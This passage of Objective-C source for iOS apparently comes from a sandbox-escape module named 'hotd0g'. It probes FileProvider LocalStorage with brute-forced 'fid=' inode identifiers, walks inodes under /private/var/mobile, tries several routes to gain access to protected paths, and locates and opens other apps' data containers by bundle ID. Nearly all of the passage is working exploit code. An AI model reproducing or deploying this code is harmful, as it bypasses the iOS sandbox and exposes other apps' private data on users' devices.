    if (!openable && outErr) *outErr = [NSString stringWithFormat:@"resolved %@ but denied (%s)", resolved ?: @"?", strerror(errno)];
    return openable;
}

static unsigned long long wq_hd_walk_inode(NSString *canonical)
{
    if (!wq_hd_is_supported_path(canonical)) {
        return 0;
    }

    [gHDLock lock];
    NSNumber *cachedIno = gHDKnownInodes[canonical];
    NSNumber *mobileRootIno = gHDKnownInodes[@"/private/var/mobile"];
    BOOL alreadyTriedRoot = gHDTriedRootScan;
    [gHDLock unlock];
    if (cachedIno.unsignedLongLongValue > 0) {
        return cachedIno.unsignedLongLongValue;
    }

    unsigned long long rootIno = mobileRootIno.unsignedLongLongValue;
    if (!rootIno) {
        struct stat mst = {0};
        if (lstat("/private/var/mobile", &mst) == 0 && mst.st_ino > 0) {
            rootIno = mst.st_ino;
        } else if (!alreadyTriedRoot) {
            [gHDLock lock];
            gHDTriedRootScan = YES;
            [gHDLock unlock];
            for (unsigned long long i = 1; i <= 512; i++) {
                NSString *resolved = nil;
                if (wq_hd_probe_provider(@"com.apple.FileProvider.LocalStorage", @"", [NSString stringWithFormat:@"fid=%llu", i], &resolved, NULL)) {
                    if ([resolved isEqualToString:@"/private/var/mobile"]) {
                        rootIno = i;
                        break;
                    }
                }
            }
        }
        if (rootIno > 0) {
            [gHDLock lock];
            gHDKnownInodes[@"/private/var/mobile"] = @(rootIno);
            [gHDLock unlock];
        }
    }
    if (!rootIno) return 0;
    if ([canonical isEqualToString:@"/private/var/mobile"]) return rootIno;

    NSArray<NSString *> *comps = canonical.pathComponents; // "/", "private", "var", "mobile", ...
    if (comps.count < 4) return 0;

    NSString *curPath = @"/private/var/mobile";
    unsigned long long curIno = rootIno;
    for (NSUInteger i = 4; i < comps.count; i++) {
        NSString *want = comps[i];
        NSString *nextPath = [curPath stringByAppendingPathComponent:want];

        [gHDLock lock];
        NSNumber *stepCached = gHDKnownInodes[nextPath];
        [gHDLock unlock];
        if (stepCached.unsignedLongLongValue > 0) {
            curIno = stepCached.unsignedLongLongValue;
            curPath = nextPath;
            continue;
        }

        struct stat childStat = {0};
        if (lstat(nextPath.fileSystemRepresentation, &childStat) == 0 && childStat.st_ino > 0) {
            curIno = childStat.st_ino;
            curPath = nextPath;
            [gHDLock lock];
            gHDKnownInodes[curPath] = @(curIno);
            [gHDLock unlock];
            continue;
        }

        if (!wq_hd_probe_provider(@"com.apple.FileProvider.LocalStorage", @"", [NSString stringWithFormat:@"fid=%llu", curIno], NULL, NULL)) {
            return 0;
        }

        DIR *d = opendir(curPath.fileSystemRepresentation);
        if (!d) return 0;
        unsigned long long nextIno = 0;
        struct dirent *e = NULL;
        while ((e = readdir(d)) != NULL) {
            if (strcmp(e->d_name, want.fileSystemRepresentation) == 0) {
                nextIno = e->d_ino;
                break;
            }
        }
        closedir(d);
        if (!nextIno) return 0;

        curIno = nextIno;
        curPath = nextPath;
        [gHDLock lock];
        gHDKnownInodes[curPath] = @(curIno);
        [gHDLock unlock];
    }
    return curIno;
}

static BOOL wq_hd_try_fid_route(NSString *canonical, NSString **outErr)
{
    if (!wq_hd_is_supported_path(canonical)) {
        return NO;
    }
    unsigned long long ino = 0;
    struct stat st = {0};
    if (lstat(canonical.fileSystemRepresentation, &st) == 0 && st.st_ino > 0) {
        ino = st.st_ino;
    } else {
        ino = wq_hd_walk_inode(canonical);
    }
    if (!ino) {
        if (outErr) *outErr = @"inode unknown";
        return NO;
    }

    NSString *resolved = nil;
    if (!wq_hd_probe_provider(@"com.apple.FileProvider.LocalStorage", @"", [NSString stringWithFormat:@"fid=%llu", ino], &resolved, outErr)) {
        return NO;
    }
    BOOL openable = wq_hd_verify_openable(canonical);
    if (!openable && outErr) *outErr = [NSString stringWithFormat:@"fid=%llu resolved %@ but denied (%s)", ino, resolved ?: @"?", strerror(errno)];
    return openable;
}

#endif // TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR

BOOL wq_hotd0g_cached_available(void)
{
    return atomic_load(&gHDAtomicStatus) == 1;
}

NSString *wq_hotd0g_status_summary(void)
{
#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
    wq_hd_init_state();
    [gHDLock lock];
    NSString *s = gHDStatusSummary;
    [gHDLock unlock];
    return s.length ? s : (atomic_load(&gHDAtomicStatus) == 1 ? @"active" : @"not probed yet");
#else
    return @"macOS/simulator unsupported";
#endif
}

BOOL wq_hotd0g_is_available(void)
{
#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
    int cached = atomic_load(&gHDAtomicStatus);
    if (cached == 1) {
        return YES;
    }
    if ([NSThread isMainThread]) {
        return NO;
    }

    wq_hd_init_state();
    if (cached == -1) {
        [gHDLock lock];
        BOOL recentFailure = (CFAbsoluteTimeGetCurrent() - gHDLastFailureAt) < 10.0;
        [gHDLock unlock];
        if (recentFailure) return NO;
    }

    NSString *reason = nil;
    BOOL ok = wq_hd_connect(&reason) && wq_hd_ensure_carrier(NULL, NULL, &reason);
    if (!ok) {
        [gHDLock lock];
        gHDLastFailureAt = CFAbsoluteTimeGetCurrent();
        if (reason.length) gHDStatusSummary = reason;
        [gHDLock unlock];
    }
    atomic_store(&gHDAtomicStatus, ok ? 1 : -1);
    wq_log(@"hotd0g: availability probe -> %@ (%@)", ok ? @"active" : @"unavailable", wq_hotd0g_status_summary());
    return ok;
#else
    return NO;
#endif
}

BOOL wq_hotd0g_grant_path(NSString *path)
{
#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
    NSString *canonical = wq_hd_norm(path);
    if (!canonical.length || !wq_hd_is_supported_path(canonical)) {
        return NO;
    }

    struct stat st = {0};
    if (lstat(canonical.fileSystemRepresentation, &st) != 0 && errno == ENOENT) {
        NSString *parent = canonical.stringByDeletingLastPathComponent;
        if (parent.length > 1 && access(parent.fileSystemRepresentation, R_OK | X_OK) == 0) {
            return NO;
        }
    }

    if (wq_hd_verify_openable(canonical)) {
        return YES;
    }

    if ([NSThread isMainThread] && atomic_load(&gHDAtomicStatus) != 1) {
        return NO;
    }

    wq_hd_init_state();
    [gHDLock lock];
    BOOL alreadyGranted = [gHDGrantedPaths containsObject:canonical];
    BOOL knownFailed = [gHDFailedPaths containsObject:canonical];
    BOOL recentFailure = (atomic_load(&gHDAtomicStatus) == -1 && (CFAbsoluteTimeGetCurrent() - gHDLastFailureAt) < 5.0);
    [gHDLock unlock];
    if (alreadyGranted && wq_hd_verify_openable(canonical)) {
        return YES;
    }
    if (knownFailed || recentFailure) {
        return NO;
    }

    NSString *photosErr = nil;
    NSString *fidErr = nil;
    NSString *plainErr = nil;
    if (wq_hd_try_photos_route(canonical, &photosErr)
        || wq_hd_try_fid_route(canonical, &fidErr)
        || wq_hd_try_plain_bookmark(canonical, &plainErr)) {
        atomic_store(&gHDAtomicStatus, 1);
        [gHDLock lock];
        if (gHDGrantedPaths.count >= 1024) [gHDGrantedPaths removeAllObjects];
        [gHDGrantedPaths addObject:canonical];
        [gHDLock unlock];
        return YES;
    }

    NSString *detail = [NSString stringWithFormat:@"%@ failed (photos=%@, fid=%@, plain=%@)",
                        canonical.lastPathComponent,
                        photosErr ?: @"skip", fidErr ?: @"skip", plainErr ?: @"skip"];
    wq_log(@"hotd0g: grant %@", detail);
    if ([canonical isEqualToString:@"/private/var/mobile"]
        || [canonical isEqualToString:@"/private/var/mobile/Media"]
        || [canonical isEqualToString:@"/private/var/mobile/Library"]
        || [canonical isEqualToString:@"/private/var/mobile/Containers"]) {
        wq_hd_set_status(detail);
    }

    [gHDLock lock];
    if (gHDFailedPaths.count >= 2048) [gHDFailedPaths removeAllObjects];
    [gHDFailedPaths addObject:canonical];
    [gHDLock unlock];
    return NO;
#else
    (void)path;
    return NO;
#endif
}

NSArray<NSString *> *_Nullable wq_hotd0g_enumerate_dir(NSString *basePath)
{
#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
    NSString *canonical = wq_hd_norm(basePath);
    if (!wq_hd_is_supported_path(canonical)) return nil;
    if (!wq_hotd0g_grant_path(canonical)) return nil;

    DIR *d = opendir(canonical.fileSystemRepresentation);
    if (!d) return nil;

    NSMutableArray<NSString *> *paths = [NSMutableArray array];
    struct dirent *e = NULL;
    while ((e = readdir(d)) != NULL) {
        if (strcmp(e->d_name, ".") == 0 || strcmp(e->d_name, "..") == 0) continue;
        NSString *name = [NSString stringWithUTF8String:e->d_name];
        if (!name.length) continue;
        NSString *full = [canonical stringByAppendingPathComponent:name];
        [paths addObject:full];
    }
    closedir(d);

    [paths sortUsingSelector:@selector(localizedStandardCompare:)];
    return paths.count ? paths : nil;
#else
    (void)basePath;
    return nil;
#endif
}

NSString *_Nullable wq_hotd0g_app_data_container(NSString *bundleID)
{
#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
    if (!bundleID.length) return nil;
    NSArray<NSString *> *apps = wq_hotd0g_enumerate_dir(@"/private/var/mobile/Containers/Data/Application");
    for (NSString *dir in apps) {
        char buf[2048];
        ssize_t xn = getxattr(dir.fileSystemRepresentation, "com.apple.containermanager.identity", buf, sizeof(buf) - 1, 0, 0);
        if (xn > 0) {
            buf[xn] = '\0';
            NSString *raw = [NSString stringWithUTF8String:buf];
            NSString *prefix = [NSString stringWithFormat:@"identifier: %@", bundleID];
            if ([raw containsString:prefix]) {
                (void)wq_hotd0g_grant_path(dir);
                return dir;
            }
        }
        NSString *meta = [dir stringByAppendingPathComponent:@".com.apple.mobile_container_manager.metadata.plist"];
        if (wq_hotd0g_grant_path(dir) && access(meta.fileSystemRepresentation, R_OK) == 0) {
            NSData *data = [NSData dataWithContentsOfFile:meta];
            NSDictionary *plist = data ? [NSPropertyListSerialization propertyListWithData:data options:0 format:nil error:nil] : nil;
            NSString *ident = [plist isKindOfClass:NSDictionary.class] ? plist[@"MCMMetadataIdentifier"] : nil;
            if ([ident isKindOfClass:NSString.class] && [ident isEqualToString:bundleID]) {
                return dir;
            }
        }
    }
    return nil;
#else
    (void)bundleID;
    return nil;
#endif
}
